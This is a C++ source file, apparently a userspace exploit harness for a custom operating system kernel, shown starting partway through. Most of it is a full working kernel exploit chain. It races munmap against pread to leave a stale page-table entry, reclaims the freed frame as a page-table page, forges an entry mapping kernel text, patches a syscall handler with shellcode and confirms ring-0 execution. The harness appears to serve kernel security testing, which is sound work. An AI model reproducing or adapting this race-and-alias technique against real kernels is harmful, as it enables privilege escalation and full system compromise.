    uprintf("ASTRA_USERMEM_RACE_NO_HIT rounds=%lu errs=%lu\n",
            (unsigned long)i, (unsigned long)setup_errs);
    return 1;
}

/* ────────────────────────────────────────────────────────────────────────
 * V2 full chain: stale user PTE -> page-table UAF -> kernel text patch
 *
 * Race priming (same as usermem_race): V loops pread() into a 4K anon VMA;
 * U munmaps that VMA while V is faulting/copying.  do_munmap() clears PTE
 * under AS.lock, releases vm.lock, then erases the interval; V's
 * ummu_ensure_page() can re-install a PTE while the VMA is still in the tree.
 * teardown then frees the backing frame without clearing that late PTE.
 *
 * U (on the freeing CPU) then faults a fresh 2MiB mapping, forcing a 4K
 * page-table allocation from the same FPA order-0 cache.  If the freed frame
 * is reused as a PT page, the stale user VA directly aliases that PT page.
 * We forge an unused PTE to point at the kernel text physical page holding
 * do_arch_prctl(), patch its entry with `mov rax,0x1337; ret`, and invoke
 * arch_prctl(0xdead) from ring3.  A return of 0x1337 proves ring0 RIP control.
 * ──────────────────────────────────────────────────────────────────────── */
volatile u64 g_pt_gen = 0;
volatile u64 g_pt_stop = 0;
volatile u64 g_pt_halt = 0;
volatile u64 g_pt_v_done = 0;
volatile u64 g_pt_u_done = 0;
volatile u64 g_pt_v_ready = 0;
volatile u64 g_pt_u_ready = 0;
volatile u64 g_pt_v_va = 0;
volatile u64 g_pt_round = 0;
volatile u64 g_pt_seq = 0;
volatile u64 g_pt_target = 0;
volatile u64 g_pt_spin = 0;
volatile u64 g_pt_v_calls = 0;
volatile long g_pt_v_res = 1024;
volatile long g_pt_u_ur = 0;
volatile u64 g_pt_u_big = 0;
volatile u64 g_pt_v_cpu = 0;
volatile u64 g_pt_u_cpu = 0;
static int g_pt_src_fd = -1;
static int g_pt_dummy_fd = -1;

void pt_victim(void* arg)
{
    (void)arg;
    __atomic_store_n(&g_pt_v_cpu, user_cpu_id(), __ATOMIC_RELAXED);
    __atomic_store_n(&g_pt_v_ready, 1, __ATOMIC_RELEASE);
    u64 seen = 0;
    while (__atomic_load_n(&g_pt_stop, __ATOMIC_ACQUIRE) == 0) {
        const u64 gen = __atomic_load_n(&g_pt_gen, __ATOMIC_ACQUIRE);
        if (gen == seen) { cpu_relax(); continue; }
        seen = gen;

        const u64 va = __atomic_load_n(&g_pt_v_va, __ATOMIC_ACQUIRE);
        u64 seq = 0;
        u64 calls = 0;
        long last = 1024;
        for (;;) {
            if (__atomic_load_n(&g_pt_stop, __ATOMIC_ACQUIRE) != 0) break;
            if (__atomic_load_n(&g_pt_halt, __ATOMIC_ACQUIRE) != 0) break;
            ++seq;
            __atomic_store_n(&g_pt_seq, seq, __ATOMIC_RELEASE);
            const long r = user_pread(g_pt_src_fd, (void*)va, 1024, 0);
            ++calls;
            last = r;
            if (r != 1024) break;
            if (calls > 100000) break;
        }
        __atomic_store_n(&g_pt_v_calls, calls, __ATOMIC_RELAXED);
        __atomic_store_n(&g_pt_v_res, last, __ATOMIC_RELAXED);
        __atomic_store_n(&g_pt_v_done, gen, __ATOMIC_RELEASE);
    }
}

void pt_reclaimer(void* arg)
{
    (void)arg;
    __atomic_store_n(&g_pt_u_cpu, user_cpu_id(), __ATOMIC_RELAXED);
    __atomic_store_n(&g_pt_u_ready, 1, __ATOMIC_RELEASE);
    u64 seen = 0;
    while (__atomic_load_n(&g_pt_stop, __ATOMIC_ACQUIRE) == 0) {
        const u64 gen = __atomic_load_n(&g_pt_gen, __ATOMIC_ACQUIRE);
        if (gen == seen) { cpu_relax(); continue; }
        seen = gen;

        const u64 target = __atomic_load_n(&g_pt_target, __ATOMIC_ACQUIRE);
        while (__atomic_load_n(&g_pt_seq, __ATOMIC_ACQUIRE) < target) {
            if (__atomic_load_n(&g_pt_stop, __ATOMIC_ACQUIRE) != 0) break;
            cpu_relax();
        }
        const u64 spin = __atomic_load_n(&g_pt_spin, __ATOMIC_ACQUIRE);
        for (u64 j = 0; j < spin; ++j) cpu_relax();

        const u64 va = __atomic_load_n(&g_pt_v_va, __ATOMIC_ACQUIRE);
        const long ur = user_munmap((void*)va, 4096);
        __atomic_store_n(&g_pt_u_ur, ur, __ATOMIC_RELAXED);
        __atomic_store_n(&g_pt_halt, 1, __ATOMIC_RELEASE);
        __atomic_store_n(&g_pt_u_done, gen, __ATOMIC_RELEASE);
    }
}

int mode_pt_exploit(int argc, char** argv)
{
    u64 rounds = 500;
    if (argc >= 3) rounds = parse_u64(argv[2], rounds);
    if (rounds > 5000) rounds = 5000;

    uprintf("ASTRA_PT_EXPLOIT_BEGIN rounds=%lu\n", (unsigned long)rounds);

    static const char kMagic[] = "ASTRA_STALE_5A!";
    constexpr u64 kMagicLen = sizeof(kMagic) - 1;
    long src = user_openat((int)AT_FDCWD, "/astra_pt_src",
                           O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (src < 0) return 2;
    unsigned char pat[1024];
    for (u64 i = 0; i < sizeof pat; ++i)
        pat[i] = (unsigned char)kMagic[i % kMagicLen];
    if (user_write((int)src, pat, sizeof pat) != (long)sizeof pat) return 2;
    (void)user_close((int)src);
    long src_ro = user_openat((int)AT_FDCWD, "/astra_pt_src", O_RDONLY, 0);
    long dummy = user_openat((int)AT_FDCWD, "/astra_pt_dummy",
                             O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (src_ro < 0 || dummy < 0) return 2;
    g_pt_src_fd = (int)src_ro;
    g_pt_dummy_fd = (int)dummy;

    u_thread hv{}, hu{};
    long tv = u_thread_create(&hv, pt_victim, nullptr, 64 * 1024, 0,
                              1ull << 2);
    long tu = u_thread_create(&hu, pt_reclaimer, nullptr, 64 * 1024, 0,
                              1ull << 3);
    if (tv <= 0 || tu <= 0) return 2;
    while (__atomic_load_n(&g_pt_v_ready, __ATOMIC_ACQUIRE) == 0 ||
           __atomic_load_n(&g_pt_u_ready, __ATOMIC_ACQUIRE) == 0)
        cpu_relax();
    uprintf("ASTRA_PT_EXPLOIT_THREADS tv=%ld tu=%ld vcpu=%lu ucpu=%lu\n",
            tv, tu,
            (unsigned long)__atomic_load_n(&g_pt_v_cpu, __ATOMIC_RELAXED),
            (unsigned long)__atomic_load_n(&g_pt_u_cpu, __ATOMIC_RELAXED));

    constexpr u64 kKernelPhys = 0x1a00000ull;
    constexpr u64 kDoArchPrctlOff = 0x6d525ull;
    constexpr u64 kPageMask = 0x000FFFFFFFFFF000ull;
    const u64 target_pa = (kKernelPhys + kDoArchPrctlOff) & ~0xfffull;
    const u64 target_off = (kKernelPhys + kDoArchPrctlOff) & 0xfffull;

    u64 stale_rounds = 0;
    u64 pt_alias_rounds = 0;
    u64 win = 0;
    u64 pt_slot = 0;
    u64 pt_index = 0;
    u64 pt_entry = 0;
    long big_saved = 0;
    u64 i = 0;
    for (; i < rounds; ++i) {
        const long victim = user_mmap(nullptr, 4096,
                                      UABI_PROT_READ | UABI_PROT_WRITE,
                                      UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS,
                                      -1, 0);
        if (victim <= 0) continue;
        volatile unsigned char* vp = (volatile unsigned char*)victim;
        vp[0] = 0x5A;

        const u64 gen = i + 1;
        const u64 target = 8 + (rng_next() % 32);
        const u64 spin = rng_next() % 20001;
        __atomic_store_n(&g_pt_seq, 0, __ATOMIC_RELEASE);
        __atomic_store_n(&g_pt_halt, 0, __ATOMIC_RELEASE);
        __atomic_store_n(&g_pt_v_va, (u64)victim, __ATOMIC_RELEASE);
        __atomic_store_n(&g_pt_round, i, __ATOMIC_RELEASE);
        __atomic_store_n(&g_pt_target, target, __ATOMIC_RELEASE);
        __atomic_store_n(&g_pt_spin, spin, __ATOMIC_RELEASE);
        __atomic_store_n(&g_pt_gen, gen, __ATOMIC_RELEASE);

        while (__atomic_load_n(&g_pt_v_done, __ATOMIC_ACQUIRE) != gen ||
               __atomic_load_n(&g_pt_u_done, __ATOMIC_ACQUIRE) != gen)
            cpu_relax();

        /* Safe stale-PTE probe: kernel read_span through victim VA. */
        long chk = user_pwrite(g_pt_dummy_fd, (const void*)victim, 16, 0);
        if (chk != 16) {
            if (i < 4)
                uprintf("ASTRA_PT_EXPLOIT_ROUND round=%lu victim=0x%lx "
                        "vcalls=%lu vres=%ld ur=%ld chk=%ld\n",
                        (unsigned long)i, (unsigned long)victim,
                        (unsigned long)__atomic_load_n(&g_pt_v_calls,
                                                       __ATOMIC_RELAXED),
                        __atomic_load_n(&g_pt_v_res, __ATOMIC_RELAXED),
                        __atomic_load_n(&g_pt_u_ur, __ATOMIC_RELAXED),
                        chk);
            continue;
        }
        ++stale_rounds;

        /* Allocate on the same CPU that faulted the victim page originally:
         * its preferred FPA BCB caches the just-freed order-0 frame. */
        const long big = user_mmap(nullptr, 2ull * 1024ull * 1024ull,
                                   UABI_PROT_READ | UABI_PROT_WRITE,
                                   UABI_MAP_PRIVATE | UABI_MAP_ANONYMOUS,
                                   -1, 0);
        if (big <= 0) {
            if (i < 4) uprintf("ASTRA_PT_EXPLOIT_NO_BIG round=%lu\n",
                               (unsigned long)i);
            continue;
        }
        const u64 big_u = (u64)big;
        const u64 r2m = big_u & 0x1fffffull;
        /* Touch the first page of the *next* 2MiB region so the #PF must
         * allocate a brand-new PT page (the current region may have one). */
        const u64 probe_va = (r2m == 0) ? big_u
                                        : (big_u + (0x200000ull - r2m));
        {
            volatile unsigned char* bp = (volatile unsigned char*)probe_va;
            *bp = 0x5A;   /* #PF: allocate data page + fresh PT page */
        }
        __atomic_store_n(&g_pt_u_big, (u64)big, __ATOMIC_RELAXED);
        const u64 base2m = probe_va & ~0x1fffffull;
        const u64 pti = (probe_va >> 12) & 0x1ffull;
        volatile u64* pt = (volatile u64*)victim;
        const u64 e = pt[pti];
        bool plausible = ((e & 0x7ull) == 0x7ull) &&
                         ((e & kPageMask) != 0) &&
                         ((e & kPageMask) < 0x400000000ull);
        if (!plausible) {
            if (i < 4 || (stale_rounds <= 4))
                uprintf("ASTRA_PT_EXPLOIT_ROUND round=%lu victim=0x%lx "
                        "big=0x%lx pti=%lu e=0x%lx vcalls=%lu vres=%ld "
                        "ur=%ld\n",
                        (unsigned long)i, (unsigned long)victim,
                        (unsigned long)big, (unsigned long)pti,
                        (unsigned long)e,
                        (unsigned long)__atomic_load_n(&g_pt_v_calls,
                                                       __ATOMIC_RELAXED),
                        __atomic_load_n(&g_pt_v_res, __ATOMIC_RELAXED),
                        __atomic_load_n(&g_pt_u_ur, __ATOMIC_RELAXED));
            continue;
        }

        /* Find an untouched entry above pti inside the same 2MiB region. */
        u64 slot = 0;
        for (u64 k = pti + 1; k < 512; ++k) {
            if (pt[k] == 0) { slot = k; break; }
        }
        if (slot == 0) continue;
        ++pt_alias_rounds;
        big_saved = big;
        pt_index = pti;
        pt_slot = slot;
        pt_entry = e;
        win = base2m + (slot << 12);
        uprintf("ASTRA_PT_EXPLOIT_PT_ALIAS round=%lu victim=0x%lx "
                "big=0x%lx pti=%lu pte=0x%lx slot=%lu win=0x%lx\n",
                (unsigned long)i, (unsigned long)victim, (unsigned long)big,
                (unsigned long)pti, (unsigned long)e,
                (unsigned long)slot, (unsigned long)win);
        break;
    }

    if (pt_alias_rounds == 0) {
        uprintf("ASTRA_PT_EXPLOIT_NO_ALIAS stale=%lu rounds=%lu\n",
                (unsigned long)stale_rounds, (unsigned long)i);
        __atomic_store_n(&g_pt_stop, 1, __ATOMIC_RELEASE);
        (void)u_thread_join(&hv);
        (void)u_thread_join(&hu);
        return 1;
    }

    /* Forge an unused PTE in the aliased PT page -> kernel text physical page. */
    volatile u64* alias = (volatile u64*)__atomic_load_n(&g_pt_v_va,
                                                         __ATOMIC_ACQUIRE);
    alias[pt_slot] = target_pa | 0x8000000000000007ull;
    asm volatile("mfence" ::: "memory");

    volatile unsigned char* ktext = (volatile unsigned char*)win;
    unsigned char orig[8];
    for (u64 j = 0; j < 8; ++j) orig[j] = ktext[target_off + j];
    uprintf("ASTRA_PT_EXPLOIT_KTEXT off=0x%lx bytes=%02x %02x %02x %02x "
            "%02x %02x %02x %02x target_pa=0x%lx big=0x%lx\n",
            (unsigned long)target_off,
            orig[0], orig[1], orig[2], orig[3],
            orig[4], orig[5], orig[6], orig[7],
            (unsigned long)target_pa, (unsigned long)big_saved);

    if (orig[0] != 0x55 || orig[1] != 0x48 || orig[2] != 0x89 ||
        orig[3] != 0xe5) {
        uprintf("ASTRA_PT_EXPLOIT_BAD_KTEXT\n");
        return 1;
    }

    /* mov rax, 0x1337 ; ret */
    static const unsigned char stub[8] = {
        0x48, 0xc7, 0xc0, 0x37, 0x13, 0x00, 0x00, 0xc3
    };
    for (u64 j = 0; j < 8; ++j) ktext[target_off + j] = stub[j];
    asm volatile("mfence" ::: "memory");
    asm volatile("cpuid" : : "a"(0) : "rbx", "rcx", "rdx", "memory");

    const long rc = raw6(LINUX_NR_ARCH_PRCTL, 0xdeadull, 0, 0, 0, 0, 0);
    uprintf("ASTRA_PT_EXPLOIT_CALL arch_prctl_dead_rc=0x%lx (%ld)\n",
            (unsigned long)rc, rc);

    for (u64 j = 0; j < 8; ++j) ktext[target_off + j] = orig[j];
    asm volatile("mfence" ::: "memory");
    asm volatile("cpuid" : : "a"(0) : "rbx", "rcx", "rdx", "memory");
    const long rc2 = raw6(LINUX_NR_ARCH_PRCTL, 0xdeadull, 0, 0, 0, 0, 0);
    uprintf("ASTRA_PT_EXPLOIT_RESTORE arch_prctl_dead_rc=%ld\n", rc2);

    __atomic_store_n(&g_pt_stop, 1, __ATOMIC_RELEASE);
    (void)u_thread_join(&hv);
    (void)u_thread_join(&hu);

    if (rc == 0x1337) {
        uprintf("ASTRA_PT_EXPLOIT_RING0_OK stale=%lu pt_alias=%lu "
                "pti=%lu slot=%lu entry=0x%lx\n",
                (unsigned long)stale_rounds,
                (unsigned long)pt_alias_rounds,
                (unsigned long)pt_index, (unsigned long)pt_slot,
                (unsigned long)pt_entry);
        return 0;
    }
    uprintf("ASTRA_PT_EXPLOIT_FAIL rc=0x%lx\n", (unsigned long)rc);
    return 1;
}

/* ────────────────────────────────────────────────────────────────────────
 * V4: 40-level symlink recursion
 * ──────────────────────────────────────────────────────────────────────── */
int mode_symlink_deep()
{
    uprintf("ASTRA_SYMLINK_DEEP_BEGIN\n");
    long fd = user_openat((int)AT_FDCWD, "/astra_sym_target",
                          O_CREAT | O_RDWR | O_TRUNC, 0644);
    if (fd < 0) {
        uprintf("ASTRA_SYMLINK_DEEP_SETUP_FAIL open=%ld\n", fd);
        return 2;
    }
    (void)user_write((int)fd, "OK", 2);
    (void)user_close((int)fd);

    const int links = 40;
    for (int i = 0; i < links; ++i) {
        char linkpath[64];
        char target[64];
        if (i == links - 1)
            usnprintf(target, sizeof target, "/astra_sym_target");
        else
            usnprintf(target, sizeof target, "/astra_sym_%d", i + 1);
        usnprintf(linkpath, sizeof linkpath, "/astra_sym_%d", i);
        int r = user_symlink(target, linkpath);
        if (r != 0) {
            uprintf("ASTRA_SYMLINK_DEEP_SETUP_FAIL link=%d rc=%d\n", i, r);
            return 2;
        }
    }
    uprintf("ASTRA_SYMLINK_DEEP_CREATED links=%d\n", links);
    long ofd = user_openat((int)AT_FDCWD, "/astra_sym_0", O_RDONLY, 0);
    uprintf("ASTRA_SYMLINK_DEEP_OPEN rc=%ld\n", ofd);
    if (ofd >= 0) {
        char b[8];
        long r = user_read((int)ofd, b, sizeof b);
        uprintf("ASTRA_SYMLINK_DEEP_READ rc=%ld\n", r);
        uprintf("ASTRA_SYMLINK_DEEP_SURVIVED\n");
        return 0;
    }
    if (ofd == -ELOOP) {
        uprintf("ASTRA_SYMLINK_DEEP_BLOCKED_ELOOP\n");
        return 0;
    }
    uprintf("ASTRA_SYMLINK_DEEP_OPEN_FAIL rc=%ld\n", ofd);
    return 1;
}

}  // namespace

int main(int argc, char** argv)
{
    uprintf("ASTRA_HIJACK_BEGIN argc=%d mode=%s\n",
            argc, argc >= 2 ? argv[1] : "(none)");
    int rc = 2;
    if (argc < 2) {
        uprintf("ASTRA_HIJACK_FAIL usage\n");
        return 2;
    }
    if (str_eq(argv[1], "probe"))
        rc = mode_probe();
    else if (str_eq(argv[1], "mprotect_ro"))
        rc = mode_mprotect_ro();
    else if (str_eq(argv[1], "mmap_race"))
        rc = mode_mmap_race(argc, argv);
    else if (str_eq(argv[1], "munmap_race"))
        rc = mode_munmap_race(argc, argv);
    else if (str_eq(argv[1], "usermem_race"))
        rc = mode_usermem_race(argc, argv);
    else if (str_eq(argv[1], "pt_exploit"))
        rc = mode_pt_exploit(argc, argv);
    else if (str_eq(argv[1], "symlink_deep"))
        rc = mode_symlink_deep();
    else {
        uprintf("ASTRA_HIJACK_FAIL bad_mode\n");
        return 2;
    }
    uprintf("ASTRA_HIJACK_END mode=%s rc=%d\n", argv[1], rc);
    return rc;
}

volatile unsigned long g_astra_bss_anchor[8];
